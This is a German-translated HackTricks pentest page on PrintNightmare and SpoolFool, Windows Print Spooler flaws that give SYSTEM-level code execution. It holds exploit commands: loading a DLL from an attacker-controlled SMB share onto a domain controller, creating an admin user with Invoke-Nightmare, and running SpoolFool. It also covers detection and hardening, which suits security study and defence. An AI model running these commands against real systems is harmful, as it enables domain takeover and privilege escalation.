# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (Windows-Druckwarteschlangen-Remote-Codeausführung/LPE)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare ist der Sammelbegriff für eine Reihe von Sicherheitslücken im Windows-Dienst **Druckwarteschlange** , die **beliebige Codeausführung als SYSTEM** ermöglichen und, wenn die Druckwarteschlange über RPC erreichbar ist, **Remote-Codeausführung (RCE) auf Domänencontrollern und Dateiservern**. Die am häufigsten ausgenutzten CVEs sind **CVE-2021-1675** (ursprünglich als LPE eingestuft) und **CVE-2021-34527** (vollständige RCE). Nachfolgende Sicherheitslücken wie **CVE-2021-34481 („Point & Print“)** und **CVE-2022-21999 („SpoolFool“)** zeigen, dass die Angriffsfläche noch längst nicht beseitigt ist.

Wenn Sie nach **Authentifizierungs-Erzwingung/Relay** über die Druckwarteschlange statt nach **treiberbasierter RCE/LPE** suchen, lesen Sie [diese andere Seite zum Missbrauch von Drucker-Erzwingung](printers-spooler-service-abuse.md). Auf dieser Seite geht es um das **Laden von Treibern/DLLs als SYSTEM**.

Zum separaten **Heap-Überlauf bei der Formularaufzählung** und dessen Einschränkung, dass der prozessinterne Zugriff Administratorrechte und `SeDebugPrivilege` erfordert, siehe [vom Aufrufer deklarierte Ausgabelängen und rückwärts gepackte Zeichenfolgen](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Verwundbare Komponenten und CVEs

| Jahr | CVE | Kurzname | Primitiv | Hinweise |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|„PrintNightmare #1“|LPE|Im Juni-2021-CU gepatcht, aber durch CVE-2021-34527 umgangen|
|2021|CVE-2021-34527|„PrintNightmare“|RCE/LPE|`AddPrinterDriverEx` ermöglicht authentifizierten Benutzern, eine Treiber-DLL von einer Remotefreigabe zu laden; seit August 2021 erfordert dies in der Regel abgeschwächte Point-and-Print-Richtlinien|
|2021|CVE-2021-34481|„Point & Print“|LPE|Installation nicht signierter Treiber durch Benutzer ohne Administratorrechte|
|2022|CVE-2022-21999|„SpoolFool“|LPE|Beliebige Verzeichnisse erstellen → DLL einschleusen – funktioniert auch nach den Patches von 2021|

Alle nutzen eine der **MS-RPRN-/MS-PAR-RPC-Methoden** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) aus oder missbrauchen Vertrauensbeziehungen innerhalb von **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Angriffstechniken

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Kompromittierung eines Domänencontrollers aus der Ferne (CVE-2021-34527)

Ein authentifizierter, aber **nicht privilegierter** Domänenbenutzer kann beliebige DLLs als **NT AUTHORITY\SYSTEM** auf einem Remote-Druckspooler (häufig dem DC) ausführen, indem er:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Zu den beliebten PoCs zählen **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) sowie Benjamin Delpys Module `misc::printnightmare / lsa::addsid` in **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Lokale Rechteausweitung (alle unterstützten Windows-Versionen, 2021–2024)

Dieselbe API kann **lokal** aufgerufen werden, um einen Treiber aus `C:\Windows\System32\spool\drivers\x64\3\` zu laden und SYSTEM-Rechte zu erlangen:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Aktuelle Analyse auf gepatchten Hosts

Auf einem vollständig aktualisierten Host schlagen öffentliche PrintNightmare-PoCs oft fehl, da Windows die Installation von Druckertreibern inzwischen standardmäßig auf **Administratoren beschränkt** (`RestrictDriverInstallationToAdministrators=1` seit dem 10. August 2021). Bevor Sie ein Exploit gegen ein Ziel einsetzen, prüfen Sie zunächst, ob diese Sicherheitsänderung in der Umgebung für ältere Druckerbereitstellungen rückgängig gemacht wurde:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Die beiden interessantesten schwachen Werte sind üblicherweise:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Prüfen Sie unter Linux zunächst kurz, ob das Ziel die relevanten Druck-RPC-Schnittstellen bereitstellt, bevor Sie einen PoC ausführen:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Einige neuere öffentliche Tools bieten auch einen sichereren **Prüf-/Auflistungs** -Ablauf, bevor Sie eine DLL senden:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Wenn Sie als Benutzer mit geringen Rechten `RPC_E_ACCESS_DENIED` (`0x8001011b`) erhalten, sehen Sie in der Regel das Standardverhalten nach 2021 und keinen Transportfehler.

> Unter Windows 11 22H2 und neueren Versionen ist für das Drucken über das Netzwerk standardmäßig **RPC über TCP** aktiviert; **RPC über Named Pipes** (`\PIPE\spoolss`) ist deaktiviert, sofern es nicht ausdrücklich wieder aktiviert wird. Einige ältere PoCs und Laborberichte gehen weiterhin davon aus, dass die Named Pipe erreichbar ist.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Missbrauch von Package Point & Print in „gepatchten“ Netzwerken

Viele Unternehmensumgebungen blieben nach den ursprünglichen Patches von 2021 aufgrund von **Richtlinien weiterhin anfällig** , weil Helpdesk- oder Druckserver-Workflows nach wie vor die Installation bzw. Aktualisierung von Treibern durch Benutzer ohne Administratorrechte erforderten. In der Praxis sieht der Angriffsplan dann so aus:

- Wenn Sicherheitsabfragen vollständig deaktiviert sind, ist **der klassische PrintNightmare-Angriff mit einer beliebigen DLL** weiterhin der kürzeste Weg.
- Wenn `Only use Package Point and Print` aktiviert ist, müssen Sie in der Regel auf einen **signierten, paketfähigen Treiber** ausweichen, statt einfach eine DLL abzulegen.<sup>[[3]](#references)</sup>
- Forschungen aus dem Jahr 2024 zeigten, dass **`Package Point and Print - Approved servers` allein keine sichere Vertrauensgrenze darstellt**: Kann ein Angreifer die Namensauflösung für einen zugelassenen Druckserver manipulieren oder übernehmen, können Opfer weiterhin auf einen schädlichen Server umgeleitet werden, der die Richtlinienprüfungen besteht.<sup>[[4]](#references)</sup>
- Selbst die Kombination aus UNC-Härtung und erzwungenem RPC über SMB kann anfällig sein, da moderne Clients möglicherweise auf **RPC über TCP zurückfallen**.<sup>[[4]](#references)</sup>

Deshalb geht es bei modernen Exploits im Stil von PrintNightmare oft eher um den **Missbrauch von Richtlinien zur unternehmensweiten Druckerbereitstellung** als darum, den ursprünglichen PoC von 2021 unverändert erneut auszuführen.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – Umgehung der Korrekturen von 2021

Microsofts Patches von 2021 verhinderten das Laden von Treibern aus der Ferne, **verschärften jedoch nicht die Verzeichnisberechtigungen**. SpoolFool missbraucht den Parameter `SpoolDirectory`, um ein beliebiges Verzeichnis unter `C:\Windows\System32\spool\drivers\` anzulegen, eine Payload-DLL abzulegen und den Spooler zu zwingen, sie zu laden:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Der Exploit funktioniert auf vollständig gepatchten Systemen mit Windows 7 bis Windows 11 sowie Server 2012R2 bis 2022 vor den Updates vom Februar 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Erkennung und Threat Hunting

* **PrintService-Protokolle** – Aktivieren Sie den Kanal *Microsoft-Windows-PrintService/Operational* und achten Sie bei erfolgreichen wie fehlgeschlagenen Versuchen auf **Ereignis-ID 316** (Treiber hinzugefügt/aktualisiert; enthält normalerweise die DLL-Namen). Ergänzen Sie dies durch **Ereignis-ID 808/811** bei verdächtigen Fehlern beim Laden von Spooler-Modulen oder Treibern.
* **Sysmon** – `Event ID 7` (Image geladen) oder `11/23` (Datei geschrieben/gelöscht) innerhalb von `C:\Windows\System32\spool\drivers\*`, wenn der übergeordnete Prozess **spoolsv.exe** ist.
* **Prozesshierarchie** – Alarmieren Sie, sobald **spoolsv.exe** `cmd.exe`, `rundll32.exe`, PowerShell oder einen anderen unerwarteten, nicht signierten untergeordneten Prozess startet.
* **Netzwerk-Telemetrie** – Unerwartete SMB-Abrufe von `spoolsv.exe` von angreiferkontrollierten Freigaben oder ungewöhnlicher Drucker-RPC-Datenverkehr von Servern, die nicht als Druckserver fungieren sollten, sind beides aussagekräftige Hinweise.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Gegenmaßnahmen und Härtung

1. **Patches!** – Installieren Sie das neueste kumulative Update auf jedem Windows-Host, auf dem der Druckspoolerdienst installiert ist.
2. **Deaktivieren Sie den Spooler, wenn er nicht benötigt wird**, insbesondere auf Domänencontrollern:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Blockieren Sie Remoteverbindungen** , während lokales Drucken weiterhin möglich bleibt – Gruppenrichtlinie: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Beschränken Sie Point & Print auf Administratoren** , indem Sie Folgendes festlegen:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Ausführliche Anleitungen finden Sie in Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Wenn geschäftliche Anforderungen `RestrictDriverInstallationToAdministrators=0` erzwingen, behandeln Sie alle anderen Druckerrichtlinien als **lediglich teilweise wirksame Gegenmaßnahmen**. Bevorzugen Sie mindestens **paketfähige Treiber**, aktivieren Sie **Only use Package Point and Print** und beschränken Sie **Package Point and Print - Approved servers** auf ausdrücklich zugelassene Druckserver innerhalb der Gesamtstruktur.<sup>[[3]](#references)</sup>
6. **Setzen Sie den RPC-Datenschutz für Drucker nicht zurück** , nur um fehlerhafte Druckerzuordnungen zu beheben. Umgebungen, in denen `RpcAuthnLevelPrivacyEnabled=0` gesetzt ist, machen die mit **CVE-2021-1678** eingeführte Härtung rückgängig und sollten bei einem Engagement in der Regel besonders genau geprüft werden.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Verwandte Forschung und Tools

* Module von [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – Standardimplementierung mit Impacket sowie den Modi `-check`, `-list` und `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – Wrapper mit integrierter SMB-Bereitstellung, Unterstützung mehrerer Ziele und den Modi `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – Missbrauch durch Einschleusen eines eigenen anfälligen Druckertreibers über Point & Print-Pakete
* SpoolFool-Exploit und Write-up
* 0patch-Mikropatches für SpoolFool und andere Spooler-Fehler

Wenn Sie über den Spooler **die Authentifizierung erzwingen** möchten, statt einen Treiber zu laden, wechseln Sie zu [Missbrauch des Druckerspoolerdienstes](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft – KB5005652: Neues Standardverhalten bei der Treiberinstallation über Point & Print verwalten](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Ein praktischer Leitfaden zu PrintNightmare im Jahr 2024](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare ist noch nicht vorbei](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges – Exploiting Reversing ER 11 (vollständiges Forschungs-PDF)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
